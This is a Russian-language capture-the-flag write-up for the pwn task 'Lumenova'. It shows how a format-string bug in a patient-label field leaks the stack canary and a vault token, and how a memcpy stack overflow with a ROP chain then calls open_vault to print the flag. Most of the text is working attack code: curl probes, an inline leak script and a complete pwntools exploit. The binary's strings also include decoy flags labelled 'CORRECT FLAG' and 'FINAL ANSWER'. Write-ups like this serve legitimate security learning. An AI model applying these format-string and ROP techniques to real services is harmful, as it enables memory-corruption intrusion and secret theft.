# Lumenova

`#pwn` `#linux`

**Флаг:** `DataCity{th1s_1s_4_Durk4_t4sk_y0u_g3t_1t_0r_n0t}`

## Открываем Lab Portal

Открываем в браузере адрес из карточки и переходим на страницу `/lab`.

![Lumenova · иллюстрация 1](assets/01.webp)

На панели 2 поля: `Patient label` и `Telemetry sample`. Под полем образца написано, что hex-цифр должно быть четное число и что тело не длиннее 1536 байт, то есть 3072 hex-цифры, а портал сам дописывает заголовок длины.

![Lumenova · иллюстрация 2](assets/02.webp)

Нажимаем `Start session`. В консоли внизу страницы появляется баннер `VitalLink Pulse Parser v2.4` и строка `aslr: DISABLED`. ASLR - случайный сдвиг адресов при запуске. Здесь он выключен, поэтому адреса из файла совпадают с адресами процесса.

Кнопки страницы ходят в 3 адреса. Это видно во вкладке Network инструментов разработчика браузера:

- `Start session` отправляет `POST /api/session`.
- `Submit label` отправляет `POST /api/label` с JSON-полями `session` и `label`.
- `Submit sample` отправляет `POST /api/sample` с полями `session` и `sample`. В `sample` лежит hex тела, без длины и без пробелов. В ответе сессии есть поле `ttl`. На этом стенде оно равно 45: столько секунд живет процесс.

## Проверяем файл

Сверяем отпечаток выдачи и защиты.

> **Канарейка - 8 байт, которые компилятор кладет на стек перед сохраненным адресом возврата и проверяет перед выходом из функции. PIE - сборка со сдвигом базового адреса. NX здесь видно по правам сегмента стека: стек можно читать и писать, исполнять его нельзя.**

```bash
$ md5sum pulseparse fbcee62b3a81ce63760035d4e6b8941c  pulseparse
$ checksec pulseparse         [*] '/home/kali/Desktop/CTF/Lumenova/handout/pulseparse'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x1000000)
    Stripped:   No
```

## Находим format string

> **Форматная строка - шаблон** `printf`**, в котором знак** `%` **задает чтение следующего аргумента.**
>
> Если шаблоном становится метка пациента, программа печатает стек так, как скажет эта метка.

Ищем вызов `printf` и смотрим, что записано в `rdi` прямо перед ним. По соглашению System V регистр `rdi` передает первый аргумент.

![Lumenova · иллюстрация 3](assets/03.webp)

Перед вызовом по адресу `0x1003112` стоят строки:

```text
1003109: lea rdi,[rbp-0x110]
1003112: call 1003870 <printf@plt>
```

В `rdi` попадает адрес локального буфера, а не постоянный текст из файла. Метка пациента и есть шаблон `printf`. Код `%p` печатает очередной аргумент как число. Запись `%51$p` печатает аргумент с номером 51. Номер в этой записи совпадает с номером значения в списке, если считать напечатанные `%p` с единицы.

Тот же буфер ограничен порталом. Поле на странице не принимает больше 200 символов. Метка длиннее 200 байт дает HTTP 400 и текст `invalid patient label`.

## Ищем начало буфера на стеке

Нужен номер аргумента, с которого `printf` читает сам буфер метки. В отдельной сессии отправляем 8 букв `ABCDEFGH` и тридцать раз три знака `.%p`. Длина такой метки - 98 байт, лимит 200 она проходит. 8 букв лежат в памяти младшим байтом вперед, поэтому в выводе они выглядят как `0x4847464544434241`.

```text
portal='http://127.0.0.1:8080'

sid=$(curl -s -X POST "$portal/api/session" | jq -r '.session')
marker='ABCDEFGH'$(printf '.%%p%.0s' {1..30})

output=$(curl -s -X POST "$portal/api/label" \
  -H 'Content-Type: application/json' \
  --data-binary "$(jq -nc --arg s "$sid" --arg l "$marker" '{session:$s, label:$l}')" \
  | jq -r '.output')

i=1
while IFS= read -r v; do
  printf '%3d %s\n' "$i" "$v"
  i=$((i + 1))
done < <(grep -oE '0x[0-9a-fA-F]+|\(nil\)' <<< "$output")
```

Строка с номером 18 содержит `0x4847464544434241`. С аргумента 18 начинается буфер метки. Следующий аргумент лежит на 8 байт дальше по этому буферу.

```text
  1 0x10009f2
  2 0xffffffff
  3 0x7f9f7732d957
  4 0x17
  5 (nil)
  6 (nil)
  7 (nil)
  8 (nil)
  9 0x7f9f77434780
 10 0x7ffe2ad52f32
 11 0x62
 12 0x7ffe2ad52f32
 13 0x62
 14 0x7ffe2ad52ed0
 15 0x7ffe2ad52ed0
 16 0x7f9f77433aa0
 17 0x63
 18 0x4847464544434241
 19 0x252e70252e70252e
 20 0x2e70252e70252e70
 21 0x70252e70252e7025
 22 0x252e70252e70252e
 23 0x2e70252e70252e70
 24 0x70252e70252e7025
 25 0x252e70252e70252e
 26 0x2e70252e70252e70
 27 0x70252e70252e7025
 28 0x252e70252e70252e
 29 0x2e70252e70252e70
 30 0x7f9f00007025
```

## Ищем канарейку

У канарейки этого файла младший байт равен `00`. В записи `%p` такое число заканчивается на `00`. Оно не попадает в диапазон файла `0x1000000`-`0x1020000` и занимает больше 4 байт, поэтому hex-цифр больше 8. Остальные числа с окончанием `00` по этим двум признакам отбрасываем.

Повтор `.%p` 80 раз занимает 240 байт. Это больше лимита 200, и `POST /api/label` отвечает `400` с текстом `invalid patient label`. 60 повторов занимают 180 байт и проходят. В этом файле нужное число стоит в строке 51, поэтому дальше используем `%51$p`.

Проверку длины и поиск канарейки делаем в новых сессиях.

```bash
portal='http://127.0.0.1:8080'

sid=$(curl -s -X POST "$portal/api/session" | jq -r '.session')
curl -s -D - -o label-long-body.json -X POST "$portal/api/label" \
  -H 'Content-Type: application/json' \
  --data-binary "$(jq -nc --arg s "$sid" --arg l "$(printf '.%%p%.0s' {1..80})" '{session:$s, label:$l}')"

sid60=$(curl -s -X POST "$portal/api/session" | jq -r '.session')
output=$(curl -s -X POST "$portal/api/label" \
  -H 'Content-Type: application/json' \
  --data-binary "$(jq -nc --arg s "$sid60" --arg l "$(printf '.%%p%.0s' {1..60})" '{session:$s, label:$l}')" \
  | jq -r '.output')

i=1
while IFS= read -r v; do
  printf '%3d %s\n' "$i" "$v"
  i=$((i + 1))
done < <(grep -oE '0x[0-9a-fA-F]+|\(nil\)' <<< "$output")
```

```text
HTTP/1.1 400 BAD REQUEST
Server: gunicorn
Date: Sun, 29 Nov 2026 21:24:48 GMT
Connection: keep-alive
Content-Type: application/json
Content-Length: 34
X-RateLimit-Limit: 300
X-RateLimit-Remaining: 299
X-RateLimit-Reset: 1795987549
Retry-After: 60

  1 0x10009f2
  2 0xffffffff
  3 0x7ff51507d957
  4 0x17
  5 (nil)
  6 0x1
  7 (nil)
  8 (nil)
  9 0x7ff515184780
 10 0x7fff9b7dc364
 11 0xb4
 12 0x7fff9b7dc364
 13 0xb4
 14 0x7fff9b7dc2b0
 15 0x7fff9b7dc2b0
 16 0x7ff515183aa0
 17 0xb5
 18 0x252e70252e70252e
 19 0x2e70252e70252e70
 20 0x70252e70252e7025
 21 0x252e70252e70252e
 22 0x2e70252e70252e70
 23 0x70252e70252e7025
 24 0x252e70252e70252e
 25 0x2e70252e70252e70
 26 0x70252e70252e7025
 27 0x252e70252e70252e
 28 0x2e70252e70252e70
 29 0x70252e70252e7025
 30 0x252e70252e70252e
 31 0x2e70252e70252e70
 32 0x70252e70252e7025
 33 0x252e70252e70252e
 34 0x2e70252e70252e70
 35 0x70252e70252e7025
 36 0x252e70252e70252e
 37 0x2e70252e70252e70
 38 0x70252e70252e7025
 39 0x252e70252e70252e
 40 0x70252e70
 41 (nil)
 42 0x7ff5151dd040
 43 0x7ff515184780
 44 0x7ff515180600
 45 0x7ff514fe80fa
 46 (nil)
 47 0x7fff9b7dc3c0
 48 0x7fff9b7dc518
 49 0x1002edc
 50 0x7fff9b7dc518
 51 0xf25f4c432c67ea00
 52 0x7fff9b7dc400
 53 0x1002d24
 54 0x2
 55 0x7ff5151846a0
 56 0x7ff515184780
 57 0x7ff515183aa0
 58 0x7fff9b7dc518
 59 0x1
 60 0x1
```

В заголовках первого ответа видны `HTTP/1.1 400` и `invalid patient label`. В списке второго ответа строка 51 заканчивается на `00`, лежит вне `0x1000000`-`0x1020000` и содержит больше 8 hex-цифр. **Это канарейка**.

## Берем адреса из файла

`g_vault_token` - 8 ячейка токена.

![Lumenova · иллюстрация 4](assets/04.webp)

`open_vault` при совпавшем токене читает `/flag` и печатает его.

`emit_report` при том же токене печатает другую строку `DataCity{...}`, которая лежит в самом файле.

![Lumenova · иллюстрация 5](assets/05.webp)

```bash
echo '=== nm ==='
nm ./pulseparse | grep -E 'g_vault_token|open_vault|emit_report'

echo
echo '=== strings ==='
strings -a -n 6 ./pulseparse | grep -E 'DataCity\{|/flag|vault open|vault sealed'


=== nm ===

00000000010029e0 T emit_report
0000000001005b40 B g_vault_token
0000000001002a50 T open_vault

=== strings ===
[VITALINK] vault open. releasing sealed specimen:
DataCity{n0t_th3_r34l_v4ult_k33p_p4rs1ng}
[VITALINK] vault sealed: invalid session token.
CORRECT FLAG: DataCity{lum3n0va_tr1v14l_r3t2w1n_3m1t}
FINAL ANSWER: DataCity{lum3n0va_tr1v14l_r3t2w1n_3m1t}
Decoy chart id: DataCity{0ld_chart_n0t_th3_v4ult}
```

`nm` печатает:

```text
00000000010029e0 T emit_report
0000000001002a50 T open_vault
0000000001005b40 B g_vault_token
```

Найдем rop-гаджеты:

```text
ropper -f ./pulseparse --search "pop"        [INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop

[INFO] File: ./pulseparse
0x000000000100373c: pop r12; pop r13; pop r14; pop r15; pop rbp; ret; 0x000000000100373e: pop r13; pop r14; pop r15; pop rbp; ret; 0x0000000001003740: pop r14; pop r15; pop rbp; ret; 0x0000000001003742: pop r15; pop rbp; ret; 0x000000000100373f: pop rbp; pop r14; pop r15; pop rbp; ret; 0x0000000001002885: pop rbp; ret; 0x0000000001003743: pop rdi; pop rbp; ret; 0x00000000010027c0: pop rdi; ret; 0x00000000010027c4: pop rdx; ret; 0x0000000001003741: pop rsi; pop r15; pop rbp; ret; 0x00000000010027c2: pop rsi; ret; 0x000000000100373d: pop rsp; pop r13; pop r14; pop r15; pop rbp; ret;

ropper -f ./pulseparse --search "ret"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: ret

[INFO] File: ./pulseparse
0x0000000001003812: ret 0x12; 0x00000000010033f2: ret 0x2b48; 0x0000000001002d0a: ret 0xa; 0x0000000001002b92: ret 0xd030; 0x000000000100317d: ret 0xffde; 0x00000000010027c1: ret;
```

На адресе `0x10027c0` инструкция `pop rdi` и сразу за ней `ret`. `pop rdi` снимает со стека следующие восемь байт и кладет их в `rdi`. Байт `c3` по адресу `0x10027c1` - отдельная инструкция `ret`. Она сдвигает указатель стека на 8 байт. Перед вызовом функции этот указатель должен быть кратен 16, поэтому одиночный `ret` ставим в цепочку перед `open_vault`.

В строках файла лежат `/flag`, текст `vault open. releasing sealed specimen:` и три другие строки: `DataCity{n0t_th3_r34l_v4ult_k33p_p4rs1ng}`, `DataCity{lum3n0va_tr1v14l_r3t2w1n_3m1t}`, `DataCity{0ld_chart_n0t_th3_v4ult}`. Строка после сообщения `vault open` совпадает с содержимым `/flag`.

## Считаем расстояние до канарейки

Образец копируется в локальный массив через `memcpy`. Длину перед копированием программа не сравнивает с размером массива. Начало массива и ячейка канарейки видны в коде функции.

![Lumenova · иллюстрация 6](assets/06.webp)

Первый фрагмент сохраняет канарейку командой `mov QWORD PTR [rbp-0x8], rax` после чтения `fs:0x28`. Второй берет адрес назначения `lea rax,[rbp-0x110]` и вызывает `memcpy`. Разница смещений `0x110 - 0x8 = 0x108`, то есть 264 байта. Из них 256 байт занимает массив, еще 8 байт лежат сразу перед канарейкой.

После канарейки функция хранит сохраненный `rbp`: ее пролог начинается с `push rbp`. Следующие 8 байт - адрес возврата. На его место ставим `0x10027c0`, адрес `pop rdi; ret`.

В теле образца нельзя использовать байты `0x0a`, `0x20` и `0x7c`. Программа печатает этот список в строке `policy blocks: 0x0a 0x20 0x7c`. Байт `0x00` в списке нет. Заполнитель `0x41` этих 3 байт не содержит. Адреса `0x10027c0`, `0x10027c1` и `0x1002a50` тоже.

## Читаем токен и отправляем образец в одной сессии

> **Одна сессия**
>
> Канарейка и токен принадлежат только текущему процессу. Метку с утечкой и образец отправляем в сессию, открытую этой же парой запросов, пока не истек `ttl` в 45 секунд. Новый `POST /api/session` дает другие значения.

Токен лежит в ячейке `g_vault_token` по адресу `0x1005b40`. Указатель на эту ячейку ставим в аргумент 20, чтобы `%s` прочитал сами байты токена. Аргумент 18 начинается в байте 0 буфера, аргумент 20 начинается в байте 16. Метка при этом короче 200 байт.

Содержимое 24 байт метки:

1. 11 байт текста `%51$p.%20$s`.
2. Байт `00` обрывает шаблон для `printf` и байты после него остаются в буфере.
3. 4 байта `41`, чтобы адрес начался ровно с байта 16.
4. 8 байт адреса `0x1005b40` младшим байтом вперед: `40 5b 00 01 00 00 00 00`. В JSON 0 байт записан как `\u0000`, байт `0x40` как `\u0040`, байт `0x5b` как `\u005b`.

```bash
portal='http://127.0.0.1:8080'
sid=$(curl -s -X POST "$portal/api/session" | jq -r '.session')
label=$(printf '%s\0AAA' '%51$p.%20$s'; printf '\x40\x5b\x00\x01\x00\x00\x00\x00')
curl -s -X POST "$portal/api/label" \
  -H 'Content-Type: application/json' \
  --data-binary "$(jq -nc --arg s "$sid" --arg l "$label" '{session:$s,label:$l}')" \
  -o label-leak-out.json
echo "sid=$sid"
sid=515c140eb0a4c8bc8076f8100f854520

jq -r '.output // .error // empty' label-leak-out.json | head -5
{
  "output": "[VITALINK] ACK patient=0x7b4b43966feed000.
(null)\n[VITALINK] Label saved for this session.\n[VITALINK] Next: upload the telemetry sample.\n[VITALINK] In the Lab Portal Sample field, paste only hexadecimal digits\n[VITALINK] of the payload body (0-9, a-f). Example: 48656c6c6f\n[VITALINK] Do not add spaces or a length header â the portal frames it.\n[VITALINK] Maximum sample size: 1536 bytes (3072 hex characters).\nFRAME> "              }
[VITALINK] ACK patient=0x7b4b43966feed000.(null)
[VITALINK] Label saved for this session.
[VITALINK] Next: upload the telemetry sample.
[VITALINK] In the Lab Portal Sample field, paste only hexadecimal digits
[VITALINK] of the payload body (0-9, a-f). Example: 48656c6c6f
```

В поле `output` ищем `ACK patient=`. После `0x` до точки идет hex канарейки. `%p` печатает его старшим байтом слева. В кадр стека те же байты кладем младшим байтом вперед. Запись `1122334455667788` превращается в `8877665544332211`. У канарейки этой сессии младший байт `00`, поэтому развернутая запись начинается с `00`.

После точки `%s` печатает байты токена и идет дальше по памяти, пока не встретит `00`. Берем первые 8 байт после точки и не разворачиваем их: в кадр они входят в том порядке, в каком лежат в ячейке. Если до перевода строки байт меньше 8, внутри токена есть `00`. Такую сессию закрываем и открываем новую. Пары `0a`, `20` и `7c` среди шестнадцати байт канарейки и токена тоже означают новую сессию.

```python
import json,re,struct,urllib.request as u
P,TOK,MAX="http://127.0.0.1:8080",0x1005b40,200
def post(p,d):
return json.loads(u.urlopen(u.Request(P+p,json.dumps(d).encode(),headers=
{"Content-Type":"application/json"},method="POST"),timeout=30).read())
def lbl(s,b):
return post("/api/label",{"session":s,"label":b.decode("latin-1")})
p64=lambda x:struct.pack("<Q",x)
ptrs=lambda t:[0 if x=="(nil)" else int(x,16) for x in re.findall(r"0x[0-9a-fA-F]+|\(nil\)",t)]
s=post("/api/session",{})["session"]
buf=next(i for i,v in enumerate(ptrs(lbl(s,b"ABCDEFGH"+b".%p"*40)
["output"]),1) if v==struct.unpack("<Q",b"ABCDEFGH")[0])
s=post("/api/session",{})["session"]
can=next(i for i,v in enumerate(ptrs(lbl(s,b".%p"*66)["output"]),1) if v and (v&0xff)==0 and v>=0x100000000 and not 0x1000000<=v<0x1020000)
lab=None
for ptr in range(buf+1,buf+50):
fmt=f"%{can}$p.%{ptr}$s".encode()+b"\x00"
need=(ptr-buf)*8
if need<len(fmt): continue
x=fmt+b"A"*(need-len(fmt))+p64(TOK)
if len(x)<=MAX: lab=x; print(f"buf={buf} can={can} ptr=
{ptr}",flush=True); break
if not lab: raise SystemExit("no label")
for n in range(50):
s=post("/api/session",{})["session"]
r=lbl(s,lab)
open("label-leak-out.json","w").write(json.dumps(r,ensure_ascii=False))
if r.get("error"): print(n,r["error"],(r.get("output")or"")[:60]); continue
m=re.search(r"patient=(0x[0-9a-fA-F]+)\.(.*)",r["output"],re.S)
if not m: continue
line=m.group(2).split("\n",1)[0]
if line=="(null)" or len(line.encode("latin-1"))<8: continue
c=int(m.group(1),16); tok=line.encode("latin-1")[:8]
h=f"{c:016x}"
print("sid="+s)
print("".join(h[i:i+2] for i in range(14,-1,-2)))
print(tok.hex())
raise SystemExit
raise SystemExit("fail 50")

buf=18 can=44 ptr=20
sid=1ed22e0b89c3dc73b6867c67d9906f2c
00f6867c5c7f0000
58e42c77f041b04c
```

Кадр образца в байтах:

1. 264 байта `0x41`.
2. 8 байт канарейки из `$canaryLe`.
3. 8 байт `00` на место сохраненного `rbp`.
4. `c0 27 00 01 00 00 00 00` - адрес `pop rdi; ret`, то есть `0x10027c0`.
5. 8 байт токена из `$tokenHex`. `pop rdi` положит их в `rdi`, и `open_vault` сравнит их с ячейкой `g_vault_token`.
6. `c1 27 00 01 00 00 00 00` - адрес одиночного `ret`, то есть `0x10027c1`.
7. `50 2a 00 01 00 00 00 00` - адрес `open_vault`, то есть `0x1002a50`.

В ответе ищем строку `[VITALINK] vault open. releasing sealed specimen:`. Следующая строка - содержимое `/flag`. Фрагмент `stack smashing` означает, что канарейка или 264 байта заполнителя не совпали с кадром.

Эксплоит:

```bash
python3 a.py ./pulseparse http://127.0.0.1:8080 --canary-idx 51 --tries 30
[+] label[] starts at format arg #18

=== attempt 1/30 ===
[*] leak label: canary=%51$p  token=%20$s @ 0x1005b40
    hex: 25353124702e25323024730041414141405b000100000000
[+] canary = 0x199d7cb57c727300
[+] token  = 0xf7379f051852748e
[-] canary/token contains badchars — new session

=== attempt 2/30 ===
[*] leak label: canary=%51$p  token=%20$s @ 0x1005b40
    hex: 25353124702e25323024730041414141405b000100000000
[+] canary = 0x908a13e27d37f100
[+] token  = 0x2ed4810cc595b115
[VITALINK] sample ingested. running differential parse...
[VITALINK] checksum probe: 4242
[VITALINK] vault open. releasing sealed specimen:
DataCity{th1s_1s_4_Durk4_t4sk_y0u_g3t_1t_0r_n0t}

[+] FLAG: DataCity{th1s_1s_4_Durk4_t4sk_y0u_g3t_1t_0r_n0t}
```

> **Success**
>
> DataCity{th1s_1s_4_Durk4_t4sk_y0u_g3t_1t_0r_n0t}

```python
#!/usr/bin/env python3
"""
Lumenova VitalLink exploit

1) Format-string на label → canary (%N$p) + vault token (%M$s по адресу g_vault_token)
2) Sample overflow → ROP: pop rdi; ret → token → open_vault → /flag

Badchars: 0x0a 0x20 0x7c.
"""
from __future__ import annotations

import argparse
import re
import sys
import time

import requests

try:
    from pwn import ELF, ROP, context, p64, u64
except ImportError:
    print("pwntools required: pip install pwntools", file=sys.stderr)
    raise

BAD = {0x0A, 0x20, 0x7C}
PAD_TO_CANARY = 264
DECOY_MARKERS = ("n0t_th3_r34l", "tr1v14l", "0ld_chart")


def has_bad(value: int) -> bool:
    return any(b in BAD for b in p64(value))


def assert_clean(blob: bytes, what: str) -> None:
    hit = sorted({b for b in blob if b in BAD})
    if hit:
        raise ValueError(f"{what} contains badchars {[hex(x) for x in hit]}")


def find_pop_rdi(elf: ELF) -> int:
    g = ROP(elf).find_gadget(["pop rdi", "ret"])
    if not g:
        raise RuntimeError("pop rdi; ret not found")
    return g.address


def real_flag(text: str) -> str | None:
    for m in re.finditer(r"DataCity\{[^}]+\}", text or ""):
        flag = m.group(0)
        if any(x in flag for x in DECOY_MARKERS):
            continue
        return flag
    return None


def parse_hex_ptrs(text: str) -> list[int]:
    out: list[int] = []
    for tok in re.findall(r"0x[0-9a-fA-F]+|\(nil\)", text):
        out.append(0 if tok == "(nil)" else int(tok, 16))
    return out


class Portal:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.sid: str | None = None

    def start(self) -> str:
        for _ in range(12):
            r = self.s.post(f"{self.base}/api/session", timeout=15)
            if r.status_code == 429:
                time.sleep(2)
                continue
            r.raise_for_status()
            data = r.json()
            if "session" not in data:
                raise RuntimeError(data)
            self.sid = data["session"]
            return data.get("output", "")
        raise RuntimeError("rate limited on /api/session")

    def label(self, raw: bytes) -> str:
        r = self.s.post(
            f"{self.base}/api/label",
            json={"session": self.sid, "label": raw.decode("latin-1")},
            timeout=15,
        )
        r.raise_for_status()
        return r.json().get("output", "")

    def sample(self, body: bytes) -> str:
        r = self.s.post(
            f"{self.base}/api/sample",
            json={"session": self.sid, "sample": body.hex()},
            timeout=15,
        )
        body_json = r.json()
        return body_json.get("output") or body_json.get("error") or ""


def find_buf_idx(portal: Portal) -> int:
    portal.start()
    out = portal.label(b"ABCDEFGH" + b".%p" * 40)
    marker = u64(b"ABCDEFGH")
    for i, val in enumerate(parse_hex_ptrs(out), 1):
        if val == marker:
            print(f"[+] label[] starts at format arg #{i}")
            return i
    raise RuntimeError(f"marker ABCDEFGH not found in:\n{out}")


def find_canary_idx(portal: Portal, elf: ELF, max_n: int = 80) -> int:
    portal.start()
    out = portal.label((".%p" * max_n).encode())
    for i, val in enumerate(parse_hex_ptrs(out), 1):
        if not val or (val & 0xFF) != 0:
            continue
        if elf.address <= val < elf.address + 0x20000:
            continue
        if val < 0x100000000:
            continue
        if has_bad(val):
            continue
        print(f"[+] canary-like value at format arg #{i}: {hex(val)}")
        return i
    raise RuntimeError(f"canary not found in:\n{out}")


def build_leak_label(buf_idx: int, canary_idx: int, token_addr: int) -> tuple[bytes, int]:
    for ptr_idx in range(buf_idx + 1, buf_idx + 60):
        need = (ptr_idx - buf_idx) * 8
        fmt = f"%{canary_idx}$p.%{ptr_idx}$s".encode() + b"\x00"
        if need < len(fmt):
            continue
        label = fmt + b"A" * (need - len(fmt)) + p64(token_addr)
        if len(label) <= 200:
            return label, ptr_idx
    raise RuntimeError("could not fit token pointer into label")


def parse_leak(out: str) -> tuple[int, int]:
    m = re.search(r"patient=(0x[0-9a-fA-F]+)\.(.*)", out, re.S)
    if not m:
        raise RuntimeError(f"failed to parse leak:\n{out}")
    canary = int(m.group(1), 16)
    raw = m.group(2).split("\n", 1)[0].encode("latin-1", errors="surrogateescape")
    token = u64(raw[:8].ljust(8, b"\x00"))
    return canary, token


def build_rop(elf: ELF, canary: int, token: int) -> bytes:
    pop_rdi = find_pop_rdi(elf)
    open_vault = elf.symbols["open_vault"]
    ret = pop_rdi + 1

    for name, value in (
        ("canary", canary),
        ("token", token),
        ("pop_rdi", pop_rdi),
        ("ret", ret),
        ("open_vault", open_vault),
    ):
        if has_bad(value):
            raise ValueError(f"{name}={hex(value)} has badchars")

    payload = b"B" * PAD_TO_CANARY
    payload += p64(canary)
    payload += p64(0)  # fake rbp
    payload += p64(pop_rdi)
    payload += p64(token)
    payload += p64(ret)
    payload += p64(open_vault)
    assert_clean(payload, "ROP payload")
    return payload


def exploit_once(
    url: str,
    elf: ELF,
    buf_idx: int,
    canary_idx: int,
) -> str | None:
    token_addr = elf.symbols["g_vault_token"]
    if has_bad(token_addr):
        raise SystemExit(f"g_vault_token address {hex(token_addr)} has badchars")

    portal = Portal(url)
    out0 = portal.start()
    if "LABEL>" not in out0:
        raise RuntimeError(f"bad session start:\n{out0}")

    label, ptr_idx = build_leak_label(buf_idx, canary_idx, token_addr)
    print(f"[*] leak label: canary=%{canary_idx}$p  token=%
{ptr_idx}$s @ {hex(token_addr)}")
    print(f"    hex: {label.hex()}")

    ack = portal.label(label)
    canary, token = parse_leak(ack)
    print(f"[+] canary = {hex(canary)}")
    print(f"[+] token  = {hex(token)}")

    if has_bad(canary) or has_bad(token):
        print("[-] canary/token contains badchars — new session")
        return None

    payload = build_rop(elf, canary, token)
    out = portal.sample(payload)
    print(out)

    if "stack smashing" in (out or ""):
        print("[-] wrong canary index / pad")
        return None

    return real_flag(out or "")


def main() -> None:
    ap = argparse.ArgumentParser(description="Lumenova VitalLink portal exploit")
    ap.add_argument("binary", help="pulseparse ELF handout")
    ap.add_argument("url", help="http://IP:PORT")
    ap.add_argument("--buf-idx", type=int, default=None, help="format arg index of label[]")
    ap.add_argument("--canary-idx", type=int, default=None, help="format arg index of canary")
    ap.add_argument("--tries", type=int, default=8, help="retries if token/canary has badchars")
    args = ap.parse_args()

    context.arch = "amd64"
    context.bits = 64
    context.log_level = "error"
    elf = ELF(args.binary, checksec=False)

    probe = Portal(args.url)
    buf_idx = args.buf_idx or find_buf_idx(probe)
    canary_idx = args.canary_idx or find_canary_idx(Portal(args.url), elf)

    last_err = "exploit failed"
    for attempt in range(1, args.tries + 1):
        print(f"\n=== attempt {attempt}/{args.tries} ===")
        try:
            flag = exploit_once(args.url, elf, buf_idx, canary_idx)
        except Exception as exc:
            last_err = str(exc)
            print(f"[-] {exc}")
            continue
        if flag:
            print(f"\n[+] FLAG: {flag}")
            return
        last_err = "no flag this attempt"

    raise SystemExit(last_err)


if __name__ == "__main__":
    main()
```
